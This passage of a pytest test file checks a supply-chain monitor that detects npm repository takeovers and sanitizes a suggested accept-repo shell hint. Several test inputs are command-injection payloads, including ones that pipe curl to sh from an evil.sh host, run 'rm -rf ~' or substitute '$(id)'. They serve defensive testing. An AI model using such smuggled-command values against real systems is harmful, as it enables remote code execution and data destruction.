    state = {"target": "1.0.0", "versions": ["1.0.0"], "flagged": [], "judged": ["1.0.0"]}
    if accepted is not None:
        state["accepted_repository"] = accepted
    return [(f["version"], f["evidence"][0]) for f in rules.check(_series(A, B, B), ALLTAGS, state)
            if f["rule"] == "repository_changed"]


def test_without_accepted_repository_the_second_b_fires_with_the_still_wording():
    got = _abb(None)
    assert got[1] == ("1.0.2", "repository still attacker1/pkg, first changed in 1.0.1")


@pytest.mark.parametrize("accepted", ["github:attacker1/pkg", "attacker1/pkg", "https://github.com/Attacker1/pkg.git"])
def test_the_accepted_repository_stops_repository_changed(accepted):
    assert _abb(accepted) == []


@pytest.mark.parametrize("accepted", ["github:someone/else", "", "   ", 7, ["attacker1/pkg"], {"a": 1}])
def test_another_or_malformed_accepted_repository_still_fires(accepted):
    assert [v for v, _ in _abb(accepted)] == ["1.0.1", "1.0.2"]


def test_a_check_keeps_an_accepted_repository_in_the_state_it_writes(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    world.record = _series_doc([("1.0.0", A), ("1.0.1", A)])
    world.tags = [f"v1.0.{i}" for i in range(4)]
    _state({"target": "1.0.0", "rules": [], "versions": ["1.0.0"], "flagged": [], "judged": ["1.0.0"],
            "accepted_repository": "attacker1/pkg"})
    assert release.dispatch(W)["verdict"] == "IGNORED"
    assert _saved(world)["accepted_repository"] == "attacker1/pkg"


# ---------- Q-13f-18: a base that already moved the repository; Q-13f-19: the slug in the hint ----------

@pytest.mark.parametrize("level", ["ALERT", "REVIEW"])
def test_a_takeover_before_the_first_check_is_never_ignored_never_pinned_and_judges_nothing(
        monkeypatch, level):
    monkeypatch.setattr(rules, "TAKEOVER_LEVEL", level)
    doc = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B), ("1.0.3", B)])
    tags = [f"v1.0.{i}" for i in range(4)]
    out = rules.outcome(doc, tags)
    assert out["fired"] == ["repository_changed"]
    assert out["verdict"] == level and out["verdict"] != "IGNORED" and out["good"] is None
    assert out["flags"][0]["evidence"][0] == (
        "repository differs between 1.0.1 and 1.0.2, before the first check; "
        "Pagelog has not judged either one")
    assert rules.tag_repo(doc, None) is None
    assert urls.release_page_urls(doc, None) == ["https://www.npmjs.com/package/pagelog-test-package"]
    assert rules.judged_now(doc, None, tags) == []


def test_a_takeover_level_of_review_never_reaches_the_agent(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    monkeypatch.setattr(rules, "TAKEOVER_LEVEL", "REVIEW")
    world.record = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B), ("1.0.3", B)])
    world.tags = [f"v1.0.{i}" for i in range(4)]
    r = release.dispatch(W)
    assert r["verdict"] == "REVIEW" and r["rule"] == "repository takeover: 1.0.3"
    assert not world.model_requests and not _tag_calls(world)


def test_the_hint_names_the_watch_slug(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    watch = WatchConfig(slug="my-watch", kind="npm", npm_package="pagelog-test-package")
    world.record = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B)])
    world.tags = [f"v1.0.{i}" for i in range(4)]
    p = flow._seen_path("my-watch")
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(json.dumps({"target": "1.0.1", "rules": [], "versions": ["1.0.0", "1.0.1"],
                             "flagged": [], "judged": ["1.0.0", "1.0.1"]}))
    world.script = [text("1.0.2 changes the repository.", 1)]
    r = release.dispatch(watch)
    assert ("If the project announced this move (check its old repository or release notes): "
            "pagelog watch accept-repo my-watch attacker1/pkg") in r["package"]["evidence"]


@pytest.mark.parametrize("level", ["ALERT", "REVIEW"])
def test_a_normal_repository_move_stays_full_level_whatever_the_takeover_level(monkeypatch, level):
    monkeypatch.setattr(rules, "TAKEOVER_LEVEL", level)
    doc = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B)])
    out = rules.outcome(doc, [f"v1.0.{i}" for i in range(3)])
    assert out["fired"] == ["repository_changed"] and out["verdict"] == "ALERT" and out["bad"] == "1.0.2"


def test_the_takeover_level_does_not_depend_on_the_evidence_text(monkeypatch):
    """Q-13f-18 (c): `check` names the takeover flags in `soft_fires`; the text is not read."""
    monkeypatch.setattr(rules, "TAKEOVER_LEVEL", "REVIEW")
    real = rules._takeover

    def reworded(doc, v):
        out = real(doc, v)
        for f in out:
            f["evidence"] = ["something else entirely"]
        return out
    monkeypatch.setattr(rules, "_takeover", reworded)
    doc = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B), ("1.0.3", B)])
    out = rules.outcome(doc, [f"v1.0.{i}" for i in range(4)])
    assert out["flags"][0]["evidence"] == ["something else entirely"] and out["verdict"] == "REVIEW"
    soft: set[int] = set()
    rules.check(doc, [], None, None, soft)
    assert soft == {0}


# ---------- review fixes: the hint is never a shell command from record text; F1 to F3 ----------

NOT_SHOWN = "repository text not shown as a command; see the receipt"


@pytest.mark.parametrize("payload", ["a/b;curl${IFS}evil.sh|sh", "a/$(id)", "x/y && rm -rf ~",
                                     "git@evil.com:x/y`id`"])
def test_the_hint_never_prints_record_text_as_a_command(payload):
    doc = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", payload)])
    state = {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": [], "judged": ["1.0.0", "1.0.1"]}
    flags = [f for f in rules.check(doc, ALLTAGS, state) if f["rule"] == "repository_changed"]
    assert flags and flags[0]["evidence"][1] == NOT_SHOWN
    assert not any("accept-repo" in e for e in flags[0]["evidence"])


@pytest.mark.parametrize("watch, repo", [("axios", "-rf/x"), ("axios", "a/.."), ("-x", "a/b"),
                                         ("axios", "a/./b"), (".", "a/b")])
def test_a_leading_dash_or_a_dot_part_is_never_a_command(watch, repo):
    assert rules._accept_hint(watch, repo) == NOT_SHOWN


def test_a_clean_repository_prints_a_quoted_command():
    assert rules._accept_hint("my-watch", "attacker1/pkg").endswith("accept-repo my-watch attacker1/pkg")
    assert rules._accept_hint("my-watch", "gitlab.com/a/b").endswith("accept-repo my-watch gitlab.com/a/b")
    assert rules._accept_hint("w w", "a/b") == NOT_SHOWN


@pytest.mark.parametrize("spec", [
    [("1.0.0", A), ("1.0.1", ""), ("1.0.2", ""), ("1.0.3", A)],    # F1: the base names none
    [("1.0.0", ""), ("1.0.1", A), ("1.0.2", A)],                    # F2: the predecessor names none
    [("1.0.0", ""), ("1.0.1", ""), ("1.0.2", "")],                  # F3: neither names one
], ids=["F1", "F2", "F3"])
def test_a_takeover_needs_both_the_base_and_its_predecessor_to_name_a_repository(spec):
    doc = _series_doc(spec)
    doc["versions"] = {k: {kk: vv for kk, vv in m.items() if not (kk == "repository" and not vv)}
                       for k, m in doc["versions"].items()}
    assert rules._takeover(doc, spec[-1][0]) == []


def test_a_kept_accepted_repository_must_be_a_non_empty_string(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    world.record = _series_doc([("1.0.0", A), ("1.0.1", A)])
    world.tags = [f"v1.0.{i}" for i in range(4)]
    for i, bad in enumerate(("", "  ", 7, ["x"])):
        monkeypatch.setenv("PAGELOG_NOW", f"2026-11-28T1{i}:40:00Z")
        _state({"target": "1.0.0", "rules": [], "versions": ["1.0.0"], "flagged": [], "judged": ["1.0.0"],
                "accepted_repository": bad})
        release.dispatch(W)
        assert "accepted_repository" not in _saved(world), bad


# ---------- SF1: the takeover walks back from the base, up to MAX_WALK stable versions ----------

@pytest.mark.parametrize("level", ["ALERT", "REVIEW"])
@pytest.mark.parametrize("drop_alone", [(), ("repository_dropped",)], ids=["a", "b"])
def test_a_move_two_versions_before_the_base_is_a_takeover_on_a_first_check(monkeypatch, level, drop_alone):
    monkeypatch.setattr(rules, "TAKEOVER_LEVEL", level)
    monkeypatch.setattr(rules, "DROP_ALONE", drop_alone)
    doc = _series_doc([("1.0.0", A), ("1.0.1", B), ("1.0.2", B), ("1.0.3", B)])
    tags = [f"v1.0.{i}" for i in range(4)]
    out = rules.outcome(doc, tags)
    assert out["fired"] == ["repository_changed"] and out["verdict"] == level and out["good"] is None
    assert out["flags"][0]["evidence"][0] == (
        "repository differs between 1.0.0 and 1.0.1, before the first check; "
        "Pagelog has not judged either one")
    assert rules.tag_repo(doc, None) is None and rules.judged_now(doc, None, tags) == []
    assert urls.release_page_urls(doc, None) == ["https://www.npmjs.com/package/pagelog-test-package"]


def test_the_walk_back_stops_at_max_walk_and_a_deeper_move_is_missed():
    n = rules.MAX_WALK + 6
    spec = [(f"1.0.{i}", A if i < 3 else B) for i in range(n)]
    assert rules._takeover(_series_doc(spec), f"1.0.{n - 1}") == []         # the move is too deep
    near = [(f"1.0.{i}", A if i < n - 10 else B) for i in range(n)]
    assert len(rules._takeover(_series_doc(near), f"1.0.{n - 1}")) == 1     # within the walk


def test_a_dispatch_on_a_deeper_takeover_reads_no_attacker_tags(world):
    config.set_value("demo_repo", DEMO)
    world.record = _series_doc([("1.0.0", A), ("1.0.1", B), ("1.0.2", B), ("1.0.3", B)])
    world.tags = [f"v1.0.{i}" for i in range(4)]
    world.script = [text("the repository moved before the first check.", 1)]
    r = release.dispatch(W)
    assert r["verdict"] != "IGNORED" and r["package"]["good"] is None
    assert not any("attacker1" in c for c in world.calls) and r["tags"] is None


# ---------- the publish date in the takeover evidence ----------

def _takeover_evidence(time_entry, present=True):
    doc = _series_doc([("1.0.0", A), ("1.0.1", B), ("1.0.2", B), ("1.0.3", B)])
    if present:
        doc["time"] = {"1.0.1": time_entry}
    else:
        doc.pop("time", None)
    return rules._takeover(doc, "1.0.3")[0]["evidence"]


def test_a_valid_iso_utc_publish_date_shows_its_date_part_only():
    assert _takeover_evidence("2026-03-31T00:21:00.000Z")[1] == "the repository moved in 1.0.1, published 2026-03-31"
    assert _takeover_evidence("2026-03-31T00:21:00Z")[1].endswith("published 2026-03-31")


@pytest.mark.parametrize("entry", [None, 20260331, ["2026-03-31T00:21:00.000Z"], "yesterday",
                                   "2026-03-31T00:21:00.000Z; curl x|sh", "2026-03-31T00:21:00.000+01:00",
                                   " 2026-03-31T00:21:00.000Z", "2026-03-31", "２０２６-03-31T00:21:00.000Z"])
def test_any_other_publish_date_says_unknown_and_no_raw_text_gets_out(entry):
    line = _takeover_evidence(entry)[1]
    assert line == "the repository moved in 1.0.1, publish date unknown" and "curl" not in line


def test_a_missing_time_map_or_entry_says_unknown():
    assert _takeover_evidence(None, present=False)[1].endswith("publish date unknown")
    doc = _series_doc([("1.0.0", A), ("1.0.1", B), ("1.0.2", B), ("1.0.3", B)])
    doc["time"] = "not a map"
    assert rules._takeover(doc, "1.0.3")[0]["evidence"][1].endswith("publish date unknown")


# ---------- W5: a version with no repository field does not hide a takeover ----------

def test_a_bridge_version_with_no_repository_does_not_hide_the_takeover():
    spec = [(f"1.0.{i}", A) for i in range(4)] + [("1.0.4", "")] + [(f"1.0.{i}", B) for i in range(5, 10)]
    doc = _series_doc(spec)
    doc["versions"]["1.0.4"].pop("repository")
    tags = [f"v1.0.{i}" for i in range(10)]
    out = rules.outcome(doc, tags)
    assert out["fired"] == ["repository_changed"] and out["verdict"] == "ALERT"
    assert out["flags"][0]["evidence"][0].startswith("repository differs between 1.0.3 and 1.0.5,")
    assert rules.tag_repo(doc, None) is None and rules.judged_now(doc, None, tags) == []


def test_a_none_none_b_is_a_takeover_and_a_none_a_is_not():
    def doc_of(spec):
        d = _series_doc(spec)
        for v, r in spec:
            if not r:
                d["versions"][v].pop("repository")
        return d
    moved = doc_of([("1.0.0", A), ("1.0.1", ""), ("1.0.2", ""), ("1.0.3", B), ("1.0.4", B)])
    assert rules._takeover(moved, "1.0.4")[0]["evidence"][0].startswith(
        "repository differs between 1.0.0 and 1.0.3,")
    back = doc_of([("1.0.0", A), ("1.0.1", ""), ("1.0.2", A), ("1.0.3", A)])
    assert rules._takeover(back, "1.0.3") == []


@pytest.mark.parametrize("entry", ["2026-99-99T99:99:99Z", "2026-02-30T00:00:00.000Z",
                                   "2026-03-31T25:00:00Z", "2026-13-01T00:00:00.000Z"])
def test_a_publish_date_that_is_not_a_real_date_says_unknown(entry):
    assert _takeover_evidence(entry)[1] == "the repository moved in 1.0.1, publish date unknown"


# ---------- Q-13f-28: a first-check takeover writes a minimal state ----------

def test_a_takeover_is_told_once_then_nothing_until_a_new_release(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    spec = [(f"1.0.{i}", A) for i in range(3)] + [(f"1.0.{i}", "github:neworg/pagelog-test-package")
                                                  for i in range(3, 6)]
    world.record = _series_doc(spec)
    world.tags = [f"v1.0.{i}" for i in range(8)]

    def run(hour):
        monkeypatch.setenv("PAGELOG_NOW", f"2026-11-28T{hour}:40:00Z")
        world.script = [text("the repository moved before the first check.", 1)]
        return release.dispatch(W)

    r10 = run("10")
    assert r10["package"]["rules_fired"] == ["repository_changed"] and len(world.alerts) == 1
    state = _saved(world)
    assert state["judged"] == [] and state["flagged"] == ["1.0.3", "1.0.4", "1.0.5"]
    assert state["versions"] == [f"1.0.{i}" for i in range(6)]
    for hour in ("11", "12"):   # nothing new: nothing sent
        r = run(hour)
        assert r["verdict"] == "UNKNOWN" and r["rule"].startswith(rules.NO_CLEAN_JUDGED.replace("<watch>", W.slug)) and r["package"]["good"] is None
    assert len(world.alerts) == 1
    world.record = _series_doc(spec + [("1.0.6", "github:neworg/pagelog-test-package")])
    r13 = run("13")   # a new release: one UNKNOWN alert
    assert r13["verdict"] == "UNKNOWN" and r13["rule"].startswith(rules.NO_CLEAN_JUDGED.replace("<watch>", W.slug))
    assert len(world.alerts) == 2 and r13["package"]["good"] is None
    assert not _tag_calls(world) and not any("neworg" in c for c in world.calls)
